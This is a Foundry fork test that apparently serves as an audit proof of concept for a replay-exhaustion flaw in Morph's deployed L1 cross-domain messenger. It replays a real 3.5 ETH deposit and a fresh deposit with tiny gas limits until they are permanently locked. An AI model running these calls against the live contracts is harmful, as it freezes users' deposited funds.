// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

import "forge-std/Test.sol";

interface IL1CrossDomainMessenger {
    function replayMessage(
        address _from,
        address _to,
        uint256 _value,
        uint256 _messageNonce,
        bytes memory _message,
        uint32 _newGasLimit,
        address _refundAddress
    ) external payable;

    function replayStates(bytes32) external view returns (uint128 times, uint128 lastIndex);
    function messageSendTimestamp(bytes32) external view returns (uint256);
    function __isL1MessageDropped(bytes32) external view returns (bool);
    function maxReplayTimes() external view returns (uint256);
    function messageQueue() external view returns (address);
    function messageNonce() external view returns (uint256);
}

interface IL1MessageQueue {
    function estimateCrossDomainMessageFee(address sender, uint256 gasLimit) external view returns (uint256);
    function nextCrossDomainMessageIndex() external view returns (uint256);
}

interface IL1ETHGateway {
    function depositETH(uint256 _amount, uint256 _gasLimit) external payable;
}

/// @title Morph H-M-01 — replay-exhaustion PoC (Foundry fork, Ethereum mainnet)
/// @notice Proves end-to-end on the REAL deployed contracts (no mocks, no redeploys):
///         (a) any address can call replayMessage (no caller check);
///         (b) 3 replays with a tiny _newGasLimit succeed on L1 and burn the budget;
///         (c) the 4th replay reverts "Exceed maximum replay times" — even a
///             legitimate adequate-gas replay by a different relayer;
///         (d) the deposited ETH stays escrowed in the L1 messenger with no
///             permissionless refund/drop path (dropMessage selector absent).
/// @dev Fork-only test. No mainnet funds move: all state changes happen on the
///      fork copy. The L2-side out-of-gas is BY CONSTRUCTION: the replayed L2
///      transaction carries _newGasLimit = 30_000 while the original deposit
///      needed 398_392 gas and the relayed finalizeDepositETH call alone needs
///      far more than 30k gas on L2. The fork cannot execute L2, so the L1-side
///      exhaustion (the actual claim) is what is proven here.
/// @dev msg.value in this harness is funded from the test contract balance
///      (Foundry prank changes msg.sender, not the value source); the sender
///      the messenger sees IS the pranked attacker/relayer EOA. Economics
///      (fee + gas) are measured exactly as the messenger charges them.
contract HM01ReplayExhaustionTest is Test {
    address constant MESSENGER = 0xDc71366EFFA760804DCFC3EDF87fa2A6f1623304;
    address constant GATEWAY_ETH = 0x1C1Ffb5828c3A48B54E8910F1c75256a498aDE68;
    address constant L2_ETH_GATEWAY = 0x5300000000000000000000000000000000000006;

    // ---- Real mainnet message: 3.5 ETH deposit via L1ETHGateway ----
    // tx 0x71027479818345e70050791cd74f8df389e9332f630f3644bdcd82d8c2c6bbb3
    // block 26549345, SentMessage nonce 27789, original gasLimit 398392.
    // _message = finalizeDepositETH(receiver, receiver, 3.5 ether, 0x), receiver
    // 0x3b5036a7b90b9a6034828d9093b2a3dc0008cab4.
    address constant MSG_FROM = GATEWAY_ETH;
    address constant MSG_TO = L2_ETH_GATEWAY;
    uint256 constant MSG_VALUE = 3.5 ether;
    uint256 constant MSG_NONCE = 27789;
    uint256 constant MSG_GAS_LIMIT = 398392;
    bytes32 constant MSG_HASH = 0xcf7a541d36fe2c8740fb84963acad1297afa9f1a5f47de43cd65275640c47902;

    // Attacker replay gas: far below the 398,392 the deposit was sent with,
    // and below what the L2 relay + finalizeDepositETH call can execute with.
    uint32 constant ATTACK_GAS_LIMIT = 30_000;

    bytes32 constant SENT_MESSAGE_TOPIC =
        0x104371f3b442861a2a7b82a070afbbaab748bb13757bf47769e170e37809ec1e;

    address attacker;
    address relayer;
    address victim;

    function setUp() public {
        uint256 forkBlock = vm.envOr("FORK_BLOCK", uint256(0));
        if (forkBlock == 0) {
            vm.createSelectFork("mainnet");
        } else {
            vm.createSelectFork("mainnet", forkBlock);
        }
        attacker = makeAddr("attacker");
        relayer = makeAddr("relayer");
        victim = makeAddr("victim");
        vm.deal(address(this), 100 ether);
        vm.deal(attacker, 10 ether);
        vm.deal(relayer, 10 ether);
        vm.deal(victim, 10 ether);
        // Price replay gas at the fork block's real mainnet basefee.
        vm.txGasPrice(block.basefee);
        emit log_named_uint("forkBlock", block.number);
        emit log_named_uint("basefeeWei", block.basefee);
    }

    function _realMessage() internal pure returns (bytes memory) {
        return
            hex"232e8748"
            hex"0000000000000000000000003b5036a7b90b9a6034828d9093b2a3dc0008cab4"
            hex"0000000000000000000000003b5036a7b90b9a6034828d9093b2a3dc0008cab4"
            hex"00000000000000000000000000000000000000000000000030927f74c9de0000"
            hex"0000000000000000000000000000000000000000000000000000000000000080"
            hex"0000000000000000000000000000000000000000000000000000000000000000";
    }

    /// @notice Core PoC on the REAL 3.5 ETH mainnet message (nonce 27789).
    function test_replayExhaustion_realMessage() public {
        IL1CrossDomainMessenger m = IL1CrossDomainMessenger(MESSENGER);
        IL1MessageQueue q = IL1MessageQueue(m.messageQueue());

        // ---- Live preconditions ----
        assertEq(m.maxReplayTimes(), 3, "maxReplayTimes != 3");
        assertGt(m.messageSendTimestamp(MSG_HASH), 0, "message not enqueued");
        assertFalse(m.__isL1MessageDropped(MSG_HASH), "message dropped?!");
        (uint128 t0, ) = m.replayStates(MSG_HASH);
        emit log_named_uint("startTimes", uint256(t0));
        uint256 queueBefore = q.nextCrossDomainMessageIndex();
        uint256 messengerBalBefore = address(MESSENGER).balance;
        emit log_named_uint("messengerBalBeforeWei", messengerBalBefore);

        uint256 fee = q.estimateCrossDomainMessageFee(MSG_FROM, ATTACK_GAS_LIMIT);
        emit log_named_uint("replayFeeWei", fee);

        // ---- (b) attacker (arbitrary EOA, not victim/owner) replays 3x ----
        uint256 totalGas;
        for (uint256 i = 1; i <= 3; i++) {
            uint256 g0 = gasleft();
            vm.prank(attacker);
            m.replayMessage{value: fee}(
                MSG_FROM, MSG_TO, MSG_VALUE, MSG_NONCE, _realMessage(), ATTACK_GAS_LIMIT, attacker
            );
            uint256 used = g0 - gasleft();
            totalGas += used;
            emit log_named_uint("replayGasUsed", used);
            (uint128 t, ) = m.replayStates(MSG_HASH);
            assertEq(uint256(t), uint256(t0) + i, "times did not increment");
        }
        (uint128 t3, uint128 lastIdx) = m.replayStates(MSG_HASH);
        assertEq(uint256(t3), uint256(t0) + 3, "times != start+3");
        assertGt(uint256(lastIdx), 0, "lastIndex not set");
        assertEq(q.nextCrossDomainMessageIndex(), queueBefore + 3, "queue did not grow by 3");

        // ---- (c) 4th replay reverts — attacker, low gas ----
        vm.prank(attacker);
        vm.expectRevert("Exceed maximum replay times");
        m.replayMessage{value: fee}(
            MSG_FROM, MSG_TO, MSG_VALUE, MSG_NONCE, _realMessage(), ATTACK_GAS_LIMIT, attacker
        );

        // ---- (c) 4th replay reverts — legitimate relayer, ORIGINAL gas ----
        uint256 feeFull = q.estimateCrossDomainMessageFee(MSG_FROM, MSG_GAS_LIMIT);
        vm.prank(relayer);
        vm.expectRevert("Exceed maximum replay times");
        m.replayMessage{value: feeFull}(
            MSG_FROM, MSG_TO, MSG_VALUE, MSG_NONCE, _realMessage(), uint32(MSG_GAS_LIMIT), relayer
        );

        // ---- (d) deposit still locked in the messenger ----
        assertEq(address(MESSENGER).balance, messengerBalBefore, "messenger balance moved");
        assertGe(address(MESSENGER).balance, MSG_VALUE, "deposit not in messenger");
        assertFalse(m.__isL1MessageDropped(MSG_HASH), "message dropped?!");

        // No dropMessage function exists on the messenger (unknown selector reverts).
        (bool ok, ) = MESSENGER.call(abi.encodeWithSignature("dropMessage(bytes32)", MSG_HASH));
        assertFalse(ok, "dropMessage unexpectedly callable");

        // ---- Cost quantification (measured, at fork-block basefee) ----
        uint256 gasCost = totalGas * block.basefee;
        uint256 totalAttackerCost = 3 * fee + gasCost;
        emit log_named_uint("totalReplayGas", totalGas);
        emit log_named_uint("totalFeeWei", 3 * fee);
        emit log_named_uint("totalGasCostWei", gasCost);
        emit log_named_uint("totalAttackerCostWei", totalAttackerCost);
        emit log_string("VERDICT: CONFIRM - 3 replays exhausted budget, 4th reverts, 3.5 ETH locked");
    }

    /// @notice Find the SentMessage emitted by the fresh deposit and return its nonce + message.
    function _findFreshDeposit(
        Vm.Log[] memory logs,
        uint256 amount,
        uint256 gasLimit
    ) internal returns (uint256 nonce, bytes memory message) {
        for (uint256 i = 0; i < logs.length; i++) {
            if (logs[i].topics.length == 3 && logs[i].topics[0] == SENT_MESSAGE_TOPIC) {
                (uint256 value, uint256 n, uint256 g, bytes memory msg_) = abi.decode(
                    logs[i].data,
                    (uint256, uint256, uint256, bytes)
                );
                address from = address(uint160(uint256(logs[i].topics[1])));
                address to = address(uint160(uint256(logs[i].topics[2])));
                assertEq(from, GATEWAY_ETH, "fresh msg from != gateway");
                assertEq(to, L2_ETH_GATEWAY, "fresh msg to != L2 ETH gateway");
                assertEq(value, amount, "fresh msg value != deposit");
                assertEq(g, gasLimit, "fresh msg gas != deposit gas");
                return (n, msg_);
            }
        }
        revert("no SentMessage from fresh deposit");
    }

    /// @notice Full user journey on the fork: fresh gateway deposit, then exhaustion.
    function test_depositThenExhaustion_freshMessage() public {
        IL1CrossDomainMessenger m = IL1CrossDomainMessenger(MESSENGER);
        IL1MessageQueue q = IL1MessageQueue(m.messageQueue());
        IL1ETHGateway gw = IL1ETHGateway(GATEWAY_ETH);

        uint256 amount = 1 ether;
        uint256 gasLimit = 398392;
        uint256 fee = q.estimateCrossDomainMessageFee(GATEWAY_ETH, gasLimit);
        uint256 messengerBalBefore = address(MESSENGER).balance;

        vm.recordLogs();
        vm.prank(victim);
        gw.depositETH{value: amount + fee}(amount, gasLimit);
        Vm.Log[] memory logs = vm.getRecordedLogs();

        // Decode the SentMessage emitted by the fresh deposit.
        (uint256 nonce, bytes memory message) = _findFreshDeposit(logs, amount, gasLimit);
        assertEq(address(MESSENGER).balance, messengerBalBefore + amount, "deposit not escrowed");

        bytes32 hash = keccak256(
            abi.encodeWithSignature(
                "relayMessage(address,address,uint256,uint256,bytes)",
                GATEWAY_ETH, L2_ETH_GATEWAY, amount, nonce, message
            )
        );
        assertGt(m.messageSendTimestamp(hash), 0, "fresh message not enqueued");

        uint256 feeLow = q.estimateCrossDomainMessageFee(GATEWAY_ETH, ATTACK_GAS_LIMIT);
        for (uint256 i = 1; i <= 3; i++) {
            vm.prank(attacker);
            m.replayMessage{value: feeLow}(
                GATEWAY_ETH, L2_ETH_GATEWAY, amount, nonce, message, ATTACK_GAS_LIMIT, attacker
            );
            (uint128 t, ) = m.replayStates(hash);
            assertEq(uint256(t), i, "fresh times did not increment");
        }
        vm.prank(victim);
        vm.expectRevert("Exceed maximum replay times");
        m.replayMessage{value: fee}(
            GATEWAY_ETH, L2_ETH_GATEWAY, amount, nonce, message, uint32(gasLimit), victim
        );
        assertEq(address(MESSENGER).balance, messengerBalBefore + amount, "fresh deposit moved");
        emit log_named_uint("freshNonce", nonce);
        emit log_named_uint("freshDepositWei", amount);
        emit log_string("VERDICT: CONFIRM - fresh 1 ETH deposit exhausted by 3 low-gas replays");
    }
}
